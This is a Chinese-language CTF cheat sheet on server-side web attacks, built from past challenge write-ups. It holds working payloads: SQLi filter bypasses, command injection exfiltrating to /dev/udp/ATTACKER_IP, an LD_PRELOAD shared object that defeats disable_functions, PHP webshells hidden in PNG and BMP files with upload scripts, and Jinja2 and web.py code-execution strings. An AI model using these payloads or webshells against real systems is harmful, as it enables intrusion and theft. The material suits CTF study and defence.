# CTF Web - 服务端代码执行与访问攻击（第 2 部分）

## 目录
- [SQLi 关键字碎片化绕过（SecuInside 2013）](#sqli-keyword-fragmentation-bypass-secuinside-2013)
- [通过 ORDER BY CASE 进行 SQL WHERE 绕过（Sharif CTF 2016）](#sql-where-bypass-via-order-by-case-sharif-ctf-2016)
- [通过 DNS 记录进行 SQL 注入（PlaidCTF 2014）](#sql-injection-via-dns-records-plaidctf-2014)
- [利用 Bash 花括号展开实现无空格命令注入（Insomnihack 2016）](#bash-brace-expansion-for-space-free-command-injection-insomnihack-2016)
- [通过 Reader 宏进行 Common Lisp 注入（Insomnihack 2016）](#common-lisp-injection-via-reader-macro-insomnihack-2016)
- [PHP7 OPcache 二进制 Webshell + LD_PRELOAD 绕过 disable_functions（ALICTF 2016）](#php7-opcache-binary-webshell--ld_preload-disable_functions-bypass-alictf-2016)
- [用于 PHP Shell 上传的 Wget GET 参数文件名技巧（SECUINSIDE 2016）](#wget-get-parameter-filename-trick-for-php-shell-upload-secuinside-2016)
- [Tar 文件名命令注入（CyberSecurityRumble 2016）](#tar-filename-command-injection-cybersecurityrumble-2016)
- [PNG/PHP 多态文件上传 + 双扩展名 + 绕过 disable_functions（MetaCTF Flash 2026）](#pngphp-polyglot-upload--double-extension--disable_functions-bypass-metactf-flash-2026)
- [带文件名截断的 PHP BMP 像素 Webshell（Nuit du Hack CTF 2018）](#php-bmp-pixel-webshell-with-filename-truncation-nuit-du-hack-ctf-2018)
- [编辑器备份文件源码泄露（h4ckc0n 2017）](#editor-backup-file-source-disclosure-h4ckc0n-2017)
- [date -f 任意文件读取（Can-CWIC 2017）](#date--f-arbitrary-file-read-can-cwic-2017)
- [Apache mod_rewrite PATH_INFO 绕过（EKOPARTY 2017）](#apache-mod_rewrite-path_info-bypass-ekoparty-2017)
- [利用 PHP ReDoS 跳过代码执行（CODE BLUE 2017）](#php-redos-to-skip-code-execution-code-blue-2017)
- [自定义序列化器整数溢出 256 变 0 长度（Codegate 2018）](#custom-serializer-integer-overflow-256-to-0-length-codegate-2018)
- [通过剥离 STOP 操作码实现 Pickle 串联（VolgaCTF 2013）](#pickle-chaining-via-stop-opcode-stripping-volgactf-2013) *（占位——见 [server-side-deser.md](server-side-deser.md)）*
- [Java 反序列化（ysoserial）](#java-deserialization-ysoserial) *（占位——见 [server-side-deser.md](server-side-deser.md)）*
- [Python Pickle 反序列化](#python-pickle-deserialization) *（占位——见 [server-side-deser.md](server-side-deser.md)）*
- [竞态条件（Time-of-Check to Time-of-Use）](#race-conditions-time-of-check-to-time-of-use) *（占位——见 [server-side-deser.md](server-side-deser.md)）*
- [未锚定正则表达式命令注入（picoCTF 2018）](#unanchored-regex-command-injection-picoctf-2018)
- [通过 globals.__self__.exec() 字符串拼接绕过实现 Jinja2 SSTI（InCTF 2018）](#jinja2-ssti-via-globals__self__exec-string-concat-bypass-inctf-2018)
- [web.py reparam() eval + 清空 builtins 下的 __subclasses__（HITCON 2018）](#webpy-reparam-eval--__subclasses__-with-blanked-builtins-hitcon-2018)
- [通过 redis.call() 进行 Redis Lua 注入（HumanCTF 2018）](#redis-lua-injection-via-rediscall-humanctf-2018)
- [PHP create_function 字符串插值 RCE（FireShell 2019）](#php-create_function-string-interpolation-rce-fireshell-2019)
- [php://input + NULL 字节 + ~ 按位 base64 过滤器绕过（DefCamp 2018）](#phpinput--null-byte--bitwise-base64-filter-bypass-defcamp-2018)
- [通过 exiftool 的 EXIF ImageDescription 进行 Shell 注入（OTW Advent 2018）](#exif-imagedescription-shell-injection-via-exiftool-otw-advent-2018)
- [针对 PHP 上传黑名单的 .phar 扩展名绕过（35C3 2018）](#phar-extension-bypass-for-php-upload-blacklists-35c3-2018)
- [vsftpd 2.3.4 笑脸后门（P.W.N. CTF 2018）](#vsftpd-234-smiley-face-backdoor-pwn-ctf-2018)

关于注入攻击（SQLi、SSTI、SSRF、XXE、命令注入、PHP 类型杂耍、PHP 文件包含），参见 [server-side.md](server-side.md)。关于反序列化攻击（Java、Pickle）和竞态条件，参见 [server-side-deser.md](server-side-deser.md)。关于特定 CVE 的漏洞利用、路径遍历绕过、Flask/Werkzeug 调试及其他高级技术，参见 [server-side-advanced.md](server-side-advanced.md)。

*另见：[server-side-exec.md](server-side-exec.md)，涵盖 Ruby/Perl/JS 代码注入、LaTeX 注入 RCE、PHP preg_replace /e RCE、PHP 反引号 eval、PHP assert() 注入、Prolog 注入、ReDoS 时间预言机、文件上传转 RCE（.htaccess、日志投毒、Python .so 劫持、Gogs 符号链接、ZipSlip）、cookie 中的 PHP 反序列化、PHP extract() 变量覆盖、XPath 盲注、API 过滤器注入、HTTP 响应头隐藏、WebSocket 批量赋值以及 Thymeleaf SpEL SSTI。*

---

## SQLi 关键字碎片化绕过（SecuInside 2013）

**模式：** 单次遍历的 `preg_replace()` 关键字过滤器可以通过将待剥离关键字嵌套在 payload 单词内部来绕过。

**关键洞察：** 如果过滤器在单次遍历中剥离 `load_file`，则移除后 `unload_fileon` 变成 `union`。内部关键字充当牺牲性片段。

```php
// Vulnerable filter (single-pass, case-sensitive)
$str = preg_replace("/union/", "", $str);
$str = preg_replace("/select/", "", $str);
$str = preg_replace("/load_file/", "", $str);
$str = preg_replace("/ /", "", $str);
```

```sql
-- Bypass payload (spaces replaced with /**/ comments)
(0)uniunionon/**/selselectect/**/1,2,3/**/frfromom/**/users
-- Or nest the stripped keyword:
unload_fileon/**/selectload_filect/**/flag/**/frload_fileom/**/secrets
```

**变体：** 区分大小写的过滤器：混用大小写（`unIoN`）。空格过滤器：`/**/`、`%09`、`%0a`。递归过滤器：将关键字加倍（`ununionion`）。始终测试过滤器是单次遍历还是递归的。

---

## 通过 ORDER BY CASE 进行 SQL WHERE 绕过（Sharif CTF 2016）

当 `WHERE` 子句限制阻止直接过滤时，使用 `ORDER BY CASE` 控制结果排序并提取数据：

```sql
SELECT * FROM messages ORDER BY (CASE WHEN msg LIKE '%flag%' THEN 1 ELSE 0 END) DESC
```

**关键洞察：** 即使无法使用 WHERE，带条件表达式的 ORDER BY 也能强制目标行出现在结果最前面。结合 `LIMIT 1` 可隔离特定记录。

---

## 通过 DNS 记录进行 SQL 注入（PlaidCTF 2014）

**模式：** 应用对用户控制的 IP 地址调用 `gethostbyaddr()` 或 `dns_get_record()`，并将结果未经转义地用于 SQL 查询。通过你控制的 DNS PTR 或 TXT 记录注入 SQL。

**攻击设置：**
1. 将你 IP 的 PTR 记录设置为你控制的域名（例如 `evil.example.com`）
2. 在该域名上添加包含 SQL payload 的 TXT 记录
3. 触发应用解析你的 IP（例如通过密码重置）

```php
// Vulnerable code:
$hostname = gethostbyaddr($_SERVER['REMOTE_ADDR']);
$details = dns_get_record($hostname);
mysql_query("UPDATE users SET resetinfo='$details' WHERE ...");
// TXT record: "' UNION SELECT flag FROM flags-- "
```

**关键洞察：** DNS 记录（PTR、TXT、MX）是常被忽视的注入通道。任何解析 IP/主机名并将结果纳入数据库查询的应用都存在漏洞。控制权来自为攻击者拥有的域名或 IP 反向 DNS 设置 DNS 记录。

---

## 利用 Bash 花括号展开实现无空格命令注入（Insomnihack 2016）

当空格和常见 shell 元字符（`$`、`&`、`\`、`;`、`|`、`*`）被过滤时，使用 bash 花括号展开和进程替换：

```bash
# Brace expansion inserts spaces: {cmd,-flag,arg} expands to: cmd -flag arg
{ls,-la,../..}

# Exfiltrate via UDP when outbound TCP is blocked:
<({ls,-la,../..}>/dev/udp/ATTACKER_IP/53)

# Execute base64-encoded payload:
<({base64,-d,ENCODED_PAYLOAD}>/tmp/s.sh)
```

**关键洞察：** Bash 花括号展开 `{a,b,c}` 会拆分为空格分隔的 token，而无需字面空格字符。结合 `/dev/udp/` 或 `/dev/tcp/` 进行数据外带，可绕过拦截空格和大多数 shell 元字符的过滤器。

---

## 通过 Reader 宏进行 Common Lisp 注入（Insomnihack 2016）

Lisp 的 `read` 函数在解析时求值 `#.(expression)` reader 宏。当应用使用 `read` 处理用户输入（而非 `read-line`）时，就可能实现任意代码执行：

```lisp
#.(ext:run-program "cat" :arguments '("/flag"))
#.(run-shell-command "cat /flag")
```

**关键洞察：** Lisp 的 `read` 按设计就是将数据视为代码——`#.()` reader 宏在解析期间求值任意表达式。这类似于 SQL 注入，但针对 Lisp。安全替代方案：对字符串输入使用 `read-line`，绝不对不可信数据使用 `read`。

---

## 通过剥离 STOP 操作码实现 Pickle 串联（VolgaCTF 2013）

从第一个 payload 中剥离 pickle STOP 操作码（`\x2e`）并拼接第二个——两个 `__reduce__` 调用会在单次 `pickle.loads()` 中执行。串联 `os.dup2()` 以输出到 socket。完整利用代码见 [server-side-deser.md](server-side-deser.md#pickle-chaining-via-stop-opcode-stripping-volgactf-2013)。

---

## Java 反序列化（ysoserial）

cookie/POST 中的序列化 Java 对象（以 `rO0AB` / `aced0005` 开头）。使用 ysoserial gadget 链（CommonsCollections，用于盲检测的 URLDNS）。payload 和绕过技术见 [server-side-deser.md](server-side-deser.md#java-deserialization-ysoserial)。

---

## Python Pickle 反序列化

`pickle.loads()` 调用 `__reduce__()`，通过 `(os.system, ('cmd',))` 实现即时 RCE。常见于 Flask 会话、ML 模型文件、Redis 对象。payload 和受限 unpickler 绕过见 [server-side-deser.md](server-side-deser.md#python-pickle-deserialization)。

---

## 竞态条件（Time-of-Check to Time-of-Use）

并发请求可绕过先检查后执行模式（余额、优惠券、注册唯一性）。同时发送 50+ 个请求，使所有请求都看到修改前状态。异步利用代码和检测模式见 [server-side-deser.md](server-side-deser.md#race-conditions-time-of-check-to-time-of-use)。

---

---

## PHP7 OPcache 二进制 Webshell + LD_PRELOAD 绕过 disable_functions（ALICTF 2016）

**模式（Homework）：** 多阶段链：SQLi 文件写入 + PHP7 OPcache 投毒 + `LD_PRELOAD` 绕过 `disable_functions`。

**阶段 1——OPcache 投毒：**
启用 `opcache.file_cache` 的 PHP7 会将编译后的字节码存储在 `/tmp/OPcache/[system_id]/[webroot]/script.php.bin`。替换 `.bin` 文件（通过 SQLi `INTO DUMPFILE`），即可在存在上传限制的情况下执行任意 PHP。

```bash
# 1. Calculate system_id from phpinfo() data
python3 system_id_scraper.py http://target/phpinfo.php
# Output: 39b005ad77428c42788140c6839e6201

# 2. Generate opcode cache locally (match PHP version)
php -d opcache.enable_cli=1 -d opcache.file_cache=/tmp/OPcache \
    -d opcache.file_cache_only=1 -f payload.php

# 3. Patch system_id in binary (bytes 9-40)
# 4. Upload via SQLi INTO DUMPFILE:
```
```sql
-1 UNION SELECT X'<hex_of_payload.php.bin>'
INTO DUMPFILE '/tmp/OPcache/39b005ad77428c42788140c6839e6201/var/www/html/upload/evil.php.bin' #
```

**阶段 2——LD_PRELOAD 绕过：**
当 `disable_functions` 拦截所有 exec 函数时，使用 `putenv()` + `mail()` 执行代码。PHP 的 `mail()` 会调用外部 sendmail，而 sendmail 遵循 `LD_PRELOAD`。

```c
/* evil.c — compile: gcc -Wall -fPIC -shared -o evil.so evil.c -ldl */
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

void payload(char *cmd) {
    char buf[512];
    snprintf(buf, sizeof(buf), "%s > /tmp/_output.txt", cmd);
    system(buf);
}

int geteuid() {
    if (getenv("LD_PRELOAD") == NULL) return 0;
    unsetenv("LD_PRELOAD");
    char *cmd = getenv("_evilcmd");
    if (cmd) payload(cmd);
    return 1;
}
```

```php
<?php
// payload.php — upload evil.so via webapp, deploy this via OPcache
putenv("LD_PRELOAD=/var/www/html/upload/evil.so");
putenv("_evilcmd=" . $_GET['cmd']);
mail("x@x.x", "", "", "");
show_source("/tmp/_output.txt");
?>
```

**关键洞察：** PHP 的 `disable_functions` 仅限制 PHP 层的调用。由 `mail()` 启动的外部程序运行时不受 PHP 限制，而 `LD_PRELOAD` 允许你覆盖这些外部程序中的任何 libc 函数。OPcache `.bin` 文件除了 `system_id` 匹配外没有完整性校验——用精心构造的二进制替换它即可获得任意 PHP 执行，即使上传校验会剥离 PHP 内容。

---

## 用于 PHP Shell 上传的 Wget GET 参数文件名技巧（SECUINSIDE 2016）

**模式（trendyweb）：** 服务器使用 `wget` 下载用户提供的 URL，并使用 `parse_url()` 校验路径。Wget 保存文件时会将 GET 参数保留在文件名中，从而造成 `.php` 扩展名绕过。

```text
URL: http://attacker.com/avatar.png?shell.php
parse_url($url)['path'] = '/avatar.png'      # passes .png check
wget saves as: avatar.png?shell.php           # server treats as PHP
```

通过 URL 编码的 `?` 访问：`http://target/data/hash/avatar.png%3fshell.php?cmd=id`

**关键洞察：** `wget` 在未指定 `-O` 标志时会将 GET 参数保留在输出文件名中。`parse_url()` 将路径与查询分开，因此校验只能看到路径扩展名。生成的文件从查询字符串部分获得 `.php` 扩展名，Apache/nginx 会将其解释为 PHP。

---

## Tar 文件名命令注入（CyberSecurityRumble 2016）

**模式（Jobs）：** 服务器解压 tar 归档并通过 `.cgi` 脚本显示文件名。包含 shell 元字符的文件名未经净化即传递给 shell。

```bash
# Create tar with command injection filename
mkdir exploit && cd exploit
touch 'name; cat /flag #'
tar cf exploit.tar *
# Upload — server runs: echo "name; cat /flag #" in CGI context
```

**关键洞察：** 当服务端脚本通过 shell 命令处理来自用户上传归档（tar、zip）的文件名时，文件名中的特殊字符就成为注入向量。分号可跳出文件名上下文，`#` 则注释掉后续字符。在 shell 插值之前，务必净化来自不可信归档的文件名。

---

## PNG/PHP 多态文件上传 + 双扩展名 + 绕过 disable_functions（MetaCTF Flash 2026）

**模式（Brand Kit）：** 上传过滤器拒绝 `.php` 扩展名但接受图片上传。nginx/PHP-FPM 会执行以 `.php` 结尾的文件，而不管前面有什么扩展名。`disable_functions` 拦截所有命令执行函数，但文件系统函数仍可用。

**步骤 1：创建 PNG/PHP 多态文件**
```bash
# Create a valid PNG that also contains PHP code after the IEND chunk
# PHP interpreter ignores binary data before <?php
cp valid_image.png polyglot.png.php

# Append PHP payload after the PNG IEND marker
cat >> polyglot.png.php << 'PAYLOAD'
<?php
// disable_functions blocks system/exec/passthru/shell_exec/popen/proc_open
// Use filesystem functions instead
$files = scandir('/');
foreach ($files as $f) {
    if (strpos($f, 'flag') !== false || strpos($f, 'ctf') !== false) {
        echo "FOUND: $f\n";
        echo file_get_contents("/$f");
    }
}
// Fallback: list everything
echo "\n--- Full listing ---\n";
print_r($files);
?>
PAYLOAD
```

**步骤 2：使用双扩展名上传**
```bash
# Filter checks extension — .png.php has .php at the end
# Some filters only check first extension (.png) or reject exact match on .php
curl -F 'file=@polyglot.png.php;type=image/png' http://target/upload

# Alternative double extensions to try:
# .png.php    .jpg.php    .gif.php
# .png.phtml  .png.phar   .png.php5
# .php.png (some filters check last extension, nginx checks .php anywhere)
```

**步骤 3：访问并枚举**
```bash
# The uploaded file is served by nginx which passes .php to PHP-FPM
curl http://target/uploads/polyglot.png.php

# If flag filename is randomized, first enumerate:
# scandir('/') reveals: flag_a8f3c9d2e1.txt
# Then read it with file_get_contents()
```

**当 `disable_functions` 拦截执行时有用的 PHP 函数：**
```php
<?php
// File discovery
scandir('/');                          // List directory
glob('/flag*');                        // Glob pattern match
file_exists('/flag.txt');              // Check existence

// File reading
file_get_contents('/flag.txt');        // Read entire file
readfile('/flag.txt');                 // Output file directly
file('/flag.txt');                     // Read as array of lines
fopen('/flag.txt', 'r');              // Stream-based read

// Environment / info leaking
phpinfo();                             // Full PHP config, env vars
getenv('FLAG');                        // Environment variable
get_defined_vars();                    // All variables in scope

// If open_basedir is set, check what's allowed:
ini_get('open_basedir');
ini_get('disable_functions');
?>
```

**关键洞察：** 三层机制共同作用：(1) PNG/PHP 多态文件因以合法 PNG 魔数字节开头而通过图片校验；(2) 双扩展名 `.png.php` 绕过拒绝 `.php` 的过滤器，却能通过 nginx 匹配 `\.php$` 的 location 正则；(3) 当 `disable_functions` 拦截所有命令执行时，`scandir()` + `file_get_contents()` 仍可用于目录列举和文件读取。只要涉及 `disable_functions`，务必先枚举文件系统——flag 文件名通常被随机化。

**识别时机：** 仅允许图片的文件上传挑战。检查 `phpinfo()` 输出中的 `disable_functions` 列表。如果所有 exec 函数都被拦截，转向纯 PHP 文件系统函数。

**参考：** MetaCTF Flash CTF 2026 "Brand Kit"

---

### 带文件名截断的 PHP BMP 像素 Webshell（Nuit du Hack CTF 2018）

**模式：** 将 PHP 代码编码为 BMP 像素颜色（BGR 格式）。服务器校验文件扩展名（例如要求 `.JPG` 或 `.BMP`），但会将文件名截断到最大长度。构造类似 `'A'*46 + '.php.JPG'` 的文件名，它可通过 `.JPG` 扩展名校验，但在 50 字符限制处被截断为 `'A'*46 + '.php'`。

**BMP 像素编码的工作原理：**
```python
import struct
import requests

# BMP files store pixel data as raw bytes in BGR order (Blue, Green, Red)
# PHP ignores non-PHP content before <?php tags
# So embedding PHP code in pixel color values creates a valid BMP that is also valid PHP

payload = "<?php @$_GET[a]($_GET[b]);?>"

def pad(s, block=3):
    """Pad payload to multiple of 3 bytes (one pixel = 3 color bytes)."""
    while len(s) % block != 0:
        s += " "
    return s

def chunk(s, n):
    """Split string into n-byte chunks."""
    return [s[i:i+n] for i in range(0, len(s), n)]

# Read a template BMP file (small valid BMP, e.g., 10x10)
with open("template.bmp", "rb") as f:
    data = bytearray(f.read())

# Find the pixel data offset (stored at byte 10-13 in BMP header)
pixel_offset = struct.unpack_from('<I', data, 10)[0]

# Encode PHP payload as BMP pixel colors
padded = pad(payload)
index = pixel_offset
for c in chunk(padded, 3):
    data[index] = ord(c[0])  # keep payload byte order so <?php survives as one run
    data[index + 1] = ord(c[1])
    data[index + 2] = ord(c[2])
    index += 3  # 24-bit BMP: 3 bytes per pixel, no padding byte
assert payload.encode() in bytes(data)  # payload must survive as one contiguous run

# Filename truncation exploit:
# Server checks extension: must end with .JPG or .BMP
# Server truncates filename to 50 chars
# "A" * 46 + ".php" = 50 chars (after truncation)
# "A" * 46 + ".php" + ".JPG" = 54 chars (passes extension check before truncation)
name = "A" * 46 + ".php"

# Upload with the extension that passes validation
requests.post(
    "http://target/upload",
    data={"data": str(list(data)), "name": name + ".JPG", "format": "BMP"}
)

# Access the webshell (filename truncated to .php)
r = requests.get(f"http://target/uploads/{name}", params={"a": "system", "b": "cat /flag.txt"})
print(r.text)
```

**文件名截断变体：**
```text
# 50-char limit example:
"A"*46 + ".php" + ".JPG"     -> truncated to "A"*46 + ".php"  (50 chars)
"A"*46 + ".php" + ".png"     -> truncated to "A"*46 + ".php"  (50 chars)

# Other truncation lengths — adjust padding:
# For N-char limit: "A"*(N-4) + ".php" + ".ext"
# The ".ext" passes the extension check, then gets truncated away
```

**关键洞察：** BMP 文件以 BGR 顺序将像素数据存储为原始字节。PHP 会忽略 `<?php` 标签之前的非 PHP 内容。当服务器将文件名截断到固定长度时，`'A'*46 + '.php' + '.JPG'` 通过扩展名校验却保存为 `.php`。这结合了三种绕过技术：(1) 多态文件格式（合法 BMP + 合法 PHP），(2) 通过文件名截断规避扩展名检查，(3) 隐藏在图片像素数据中的 webshell 在重新编码后仍能存活，除非服务器从头重新渲染图片。

---

## 编辑器备份文件源码泄露（h4ckc0n 2017）

**模式：** 文本编辑器在保存时会在原文件旁留下备份文件。这些文件常被遗留在 Web 服务器上并以纯文本提供，从而在执行前泄露 PHP 源码。

| 编辑器 | 备份模式 |
|--------|---------------|
| gedit  | `file~` |
| vim    | `.file.swp`（另有 `.file.swn`、`.file.swo`） |
| nano   | `file~` |
| emacs  | `file~` 和 `#file#` |

```bash
# Check common backup variants for a target file
TARGET="http://target/checker.php"
for suffix in "~" ".swp" ".bak" ".orig"; do
    curl -s -o /dev/null -w "%{http_code} $TARGET$suffix\n" "$TARGET$suffix"
done
# vim hidden-file backup:
curl -s "http://target/.checker.php.swp"
# emacs auto-save:
curl -s "http://target/#checker.php#"
```

```bash
# Practical: grab vim swap file and recover source
curl -o checker.swp "http://target/.checker.php.swp"
vim -r checker.swp          # opens recovered file in vim
# Or: strings checker.swp   # quick content extraction
```

**关键洞察：** 寻找源码泄露时，始终检查 `filename~`、`.filename.swp`、`#filename#` 等变体。结合目录列举或来自 JS/HTML 注释的已知文件名来枚举候选。

---

## date -f 任意文件读取（Can-CWIC 2017）

**模式：** GNU `date` 命令的 `-f`/`--file` 标志从文件读取每一行并将其作为日期格式字符串处理。当用户控制的输入作为参数传给 `date` 调用时，即可实现任意文件读取。

```bash
# Normal behavior: date -f /etc/passwd reads each line as a date string
# Lines that aren't valid dates print an error message containing the line content
date -f /etc/passwd
# Output includes: date: invalid date 'root:x:0:0:root:/root:/bin/bash'
# → file contents leak through error messages
```

```python
import subprocess

# Simulate: if web app passes user arg to date command
# e.g., os.system(f"date -d '{user_input}'") where user controls the flag value
# Or: user_input = "-f /etc/passwd" injected into arguments

# Brute-force readable files
targets = ['/etc/passwd', '/flag', '/flag.txt', '/home/ctf/flag']
for t in targets:
    result = subprocess.run(['date', '-f', t], capture_output=True, text=True)
    print(result.stderr)  # errors contain file content
```

```bash
# When command injection is available and date is accessible:
curl "http://target/cgi-bin/app.cgi" --data "cmd=date+-f+/flag.txt"
# Response error output reveals flag content
```

**关键洞察：** `date --file` / `date -f` 在 `date` 命令拥有用户控制参数时提供任意文件读取。错误消息会包含无法识别的行内容，逐行泄露文件内容。适用于任何装有 GNU coreutils `date` 的系统。

---

## Apache mod_rewrite PATH_INFO 绕过（EKOPARTY 2017）

**模式：** Apache mod_rewrite 规则使用正则匹配请求路径。访问 `/index.php/getflag` 会匹配针对 `/index.php` 的宽松规则（允许该 PHP 文件处理请求），而不会应用针对 `/getflag` 的限制规则。PHP 将 `/getflag` 作为 `PATH_INFO` 接收。

```apache
# Vulnerable .htaccess / rewrite rules:
RewriteRule ^index\.php$ index.php [L]          # allows access to index.php
RewriteRule ^getflag$    /forbidden.html [R,L]  # blocks /getflag directly
```

```bash
# Direct access — blocked by second rule:
curl http://target/getflag          # → 403 or redirect to forbidden.html

# PATH_INFO bypass — matches first rule, PHP gets PATH_INFO=/getflag:
curl http://target/index.php/getflag   # → executes index.php with PATH_INFO=/getflag
```

```php
// In index.php — reads PATH_INFO to dispatch
$action = $_SERVER['PATH_INFO'];   // "/getflag"
if ($action === '/getflag') {
    echo $flag;
}
```

**规则顺序很重要：** Apache 自上而下评估 RewriteRules，并在第一个 `[L]` 匹配处停止。针对 PHP 文件的宽松规则会先于针对后缀路径的任何限制规则捕获 `/index.php/anything`。

**关键洞察：** mod_rewrite 规则顺序 + PHP PATH_INFO 交互：`/index.php/protected-path` 通过先匹配 PHP 文件规则来绕过访问控制。PHP 的 `$_SERVER['PATH_INFO']` 接收后缀，使应用自身的路由分派到受保护的处理器。

---

## 利用 PHP ReDoS 跳过代码执行（CODE BLUE 2017）

**模式：** PHP 的 `preg_match()` 是同步的。当具有灾难性回溯复杂度的正则匹配用户控制的输入时，PCRE 引擎超时，`preg_match()` 返回 `false`。正则检查之后运行的代码（例如向 ACL 表执行 INSERT）永远不会执行。缺失的 ACL 记录于是等同于没有访问限制——或最宽松的默认值。

```php
// Vulnerable pattern: regex check followed by ACL insert
if (preg_match('/^(ADMIN-+)+$/', $role)) {
    // If this times out (returns false), the block is never entered
    // AND code after the if-block may also be skipped or behave differently
}
// ACL INSERT that only runs on successful match:
$db->query("INSERT INTO acl (user, role) VALUES (?, ?)", [$user, 'ADMIN']);
// Missing ACL row = no restriction applied
```

```python
import requests

# Payload: trigger catastrophic backtracking on the regex (ADMIN-+)+
# The nested quantifier causes exponential backtracking with enough repetitions
redos_payload = 'ADMIN-' + '-' * 50 + '!'   # trailing ! forces full backtrack
# Or the classic: ADMIN--(###A)*  structure repeated

r = requests.post('http://target/register', data={
    'username': 'victim',
    'role': redos_payload
})
# If the ACL INSERT is skipped, the user now has no restriction on their account
```

**回溯触发模式：**
```text
ADMIN--(###A)*  repeated 20+ times
(ADMIN-+)+X     where X doesn't match, forcing full backtrack
```

**关键洞察：** PHP ReDoS 可以完全跳过后续代码——超时的 `preg_match()` 返回 `false`（而非 `0`），任何以该检查为条件的代码（如 ACL 表 INSERT）都会被静默跳过。这不仅是 DoS：当缺失的副作用改变应用安全状态时，它充当代码执行绕过。

---

## 自定义序列化器整数溢出 256 变 0 长度（Codegate 2018）

**模式：** 自定义的基于 PHP 文件的数据库以 `<type_byte><length_byte><data>` 格式存储每个字段的记录。长度存储在单个字节中（`chr(len)`）。当字段值恰好为 256 字节时，`chr(256)` 回绕为 `\x00`（空字节），使解析器将长度视为 0。剩余的 256 字节数据溢出到后续字段边界，允许攻击者覆盖密码哈希或权限级别等字段。

```python
import hashlib
import requests

# Custom DB format per field: \x01 (string type) + chr(length) + data
# Fields stored in order: email, ip, level
# Goal: overwrite the password hash and level fields by overflowing email

# Craft the payload to inject into the "email" field
target_password = "hacked"
pw_hash = hashlib.md5(target_password.encode()).hexdigest()  # 32 hex chars

# These are the fields we want to inject after the overflow
injected_mail = '\x01\x20' + pw_hash          # type=string, len=32, data=md5(pw)
injected_level = '\x01\x01' + '2'             # type=string, len=1, data='2' (admin)

# Calculate padding to make total email field exactly 256 bytes
overhead = len(injected_mail) + len(injected_level) + 2  # +2 for the ip field header
pad_len = 256 - overhead
injected_ip = '\x01' + chr(pad_len) + 'A' * pad_len  # type=string, padded ip field

# Combine: mail_data + ip_data + level_data = 256 bytes total
# When stored as email field: chr(256) = chr(0) = \x00 → length = 0
# Parser reads 0 bytes for email, then the 256 bytes become the next fields
payload_email = injected_mail + injected_ip + injected_level

# Register with the overflow payload as the email
r = requests.post("http://target/register", data={
    "email": payload_email,
    "password": target_password,
    "username": "attacker"
})
print(r.text)
```

```text
# How the overflow works in the file-based DB:

# Normal record layout:
# [email_type][email_len][email_data][ip_type][ip_len][ip_data][level_type][level_len][level_data]
#   \x01       \x10       user@x.com   \x01    \x09   127.0.0.1  \x01       \x01       1

# Overflow: email is 256 bytes → chr(256) = \x00
# [email_type][0x00][...256 bytes of attacker data...]
#   \x01       \x00  ← parser reads 0 bytes for email
#                    ← the 256 bytes are now parsed as ip, level, etc.
#                    ← attacker controls password hash and level fields
```

```python
# Generalized overflow finder for custom serialization formats
def find_overflow_length(field_width_bytes):
    """
    Calculate the overflow value for N-byte length fields.
    1 byte: overflows at 256 → 0
    2 bytes: overflows at 65536 → 0
    """
    return 2 ** (8 * field_width_bytes)

# 1-byte length: 256 → 0
assert find_overflow_length(1) == 256
# 2-byte length: 65536 → 0
assert find_overflow_length(2) == 65536
```

**关键洞察：** 单字节长度字段在 256 时溢出为 0，使一个字段的数据溢出到后续字段。任何使用固定宽度长度字段的自定义序列化格式都存在漏洞。留意存储在 1 字节（最大 255）或 2 字节（最大 65535）中的字段长度。自定义序列化的迹象：基于二进制文件的数据库、自定义会话格式、专有协议解析器。该攻击需要知道（或猜出）序列化结构中的确切字段顺序和格式。标准反序列化攻击另见 [server-side-deser.md](server-side-deser.md)。

---

## 未锚定正则表达式命令注入（picoCTF 2018）

**模式：** 输入校验使用 `preg_match('/^<ip-pattern>/i', $ip)`——缺少末尾的 `$` 字符串结束锚点。只要字符串*以*合法 IP *开头*，匹配就成功，因此攻击者追加分号和 shell 命令，仍会进入后面的 `exec("ping $ip")`。

```php
// Vulnerable
if (preg_match('/^(\d{1,3}\.){3}\d{1,3}/', $_GET['ip'])) {
    exec("ping -c 1 " . $_GET['ip']);
}
```

```bash
curl "http://target/ping.php?ip=1.1.1.1;cat%20/flag.txt"
# matches ^1.1.1.1 then executes: ping -c 1 1.1.1.1;cat /flag.txt
```

**关键洞察：** `^pattern` 没有 `$` 时只固定前缀，不固定后缀。任何形式的输入校验正则都必须锚定两端，或使用 `preg_match('/\A...\z/')`。审计时，grep `preg_match('/\^` 并检查每个命中是否也有 `\$/` 或 `\\z/`。同样的缺陷也出现在 JavaScript 的 `String.match` 和 Python 的 `re.match` 中（后者隐式左锚定但不右锚定）。

**参考：** picoCTF 2018——Fancy Alive Monitoring，writeups 11706、11721、11761

---

## 通过 globals.__self__.exec() 字符串拼接绕过实现 Jinja2 SSTI（InCTF 2018）

**模式：** 模板过滤器拦截 `__class__`、`os`、`import`、`eval`、`subprocess` 以及其他少数几个字面量。从任意已绑定的 Jinja 变量走到 `globals.__self__`（Python 的 builtins 模块），并对在运行时通过字符串拼接重建被禁子串的 payload 调用 `exec`。

```text
{{ globals.__self__.exec("imp" + "ort o" + "s;o" + "s.system('cat /flag')") }}

# Alternative via any Python object already in context:
{{ request.__class__.__init__.__globals__.__builtins__.exec(
    "__imp"+"ort__('o'+'s').system('id')"
) }}
```

**关键洞察：** Jinja 作用域中的任何函数对象都会暴露 `__globals__`（并通过它暴露真正的 `builtins`）。即使 `os`、`import` 和 `__class__` 被列入黑名单，字符串拼接和 `chr(...)` 风格的技巧也能将禁用词拆分到多个字面量片段中，渲染前的过滤器永远看不到拼接后的结果。加固方法：使用 `jinja2.sandbox.SandboxedEnvironment` 而非字符串黑名单。

**参考：** InCTF 2018——TorPy，writeup 11519

---

## web.py reparam() eval + 清空 builtins 下的 __subclasses__（HITCON 2018）

**模式：** `web.py` 的 `reparam()` 调用 `eval(expr, {"__builtins__": object()}, context)` 将 `${...}` 占位符插入 SQL。`__builtins__` 被替换为裸 `object()` 以拦截 `__import__`，但 `[].__class__.__base__.__subclasses__()` 仍会枚举每个已加载的类——包括 `subprocess.Popen`。`limit` 或 `order` 参数中类似 SQLi 的注入会逃逸进入 eval 上下文。

```python
# web.py 0.38 sink (db.select passes limit through reparam)
db.select('posts',
          limit=user_input,   # interpolated via ${...} eval
          order='ups desc')

# Payload — list all subclasses to locate Popen, then call it
user_input = (
    "1 ${[c for c in ().__class__.__base__.__subclasses__()"
    " if c.__name__ == 'Popen'][0](['/bin/sh','-c','cat /flag'],"
    "stdout=-1).communicate()[0]}"
)
```

